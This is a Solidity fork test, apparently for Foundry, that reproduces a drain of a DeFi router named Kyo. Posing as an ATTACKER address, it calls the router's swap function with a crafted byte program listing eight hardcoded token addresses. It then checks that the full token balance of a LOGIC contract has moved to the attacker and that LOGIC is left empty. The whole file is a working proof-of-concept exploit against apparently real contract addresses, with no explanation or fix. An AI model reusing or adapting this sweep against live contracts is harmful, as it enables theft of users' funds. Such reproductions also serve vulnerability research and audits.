// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function prank(address) external;
}
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IKyoRouter {
    function swap(address,address,address,uint256,uint256,bytes calldata) external payable returns (uint256,uint256);
}
contract KyoSweepForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ROUTER = 0xF9F3E372fC38260034a5811b41F831f1e052Afb4;
    address constant LOGIC = 0x327E6a9C4dcFD787a4238F3D605555bfF54C36a2;
    address constant NATIVE = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE;
    address constant ATTACKER = address(0x000000000000000000000000000000000000bEEF);
    address[8] tokens = [
        0x51Ba8B360feE0C88bbe4fA613aA07A85086dab28,
        0x7D5AfaBD12a30eC1e213BBcEfaCeD2ffbdE56948,
        0xEf1645a18673B5e5374377ea28a784452b4DaC70,
        0x15b36A51a52aFEDa7c82cE81C67B2f930F9e9130,
        0x0EF3fcCbC4C73BE8BB14411cFe801df141e309C0,
        0xa39d86CE85CaE7549dA7c8f9A59FC6D7148C7eFb,
        0xDFbB3961e4fb060eCE169811d8881591D6A9a5aE,
        0xA1e87F506118AD30D6A35102c6C1226A4830Dd52
    ];
    function test_sweep() public {
        uint256[8] memory before;
        bytes memory program;
        for (uint i=0;i<8;i++){ before[i]=IERC20(tokens[i]).balanceOf(LOGIC); program=abi.encodePacked(program,bytes1(0x00),tokens[i]); }
        vm.prank(ATTACKER);
        (uint256 amountIn, uint256 amountOut) = IKyoRouter(ROUTER).swap(LOGIC, NATIVE, tokens[0], 0, 0, program);
        require(amountIn==0 && amountOut==before[0], "deltas");
        for (uint i=0;i<8;i++){
            require(IERC20(tokens[i]).balanceOf(ATTACKER)==before[i], "attacker");
            require(IERC20(tokens[i]).balanceOf(LOGIC)==0, "logic");
        }
    }
}
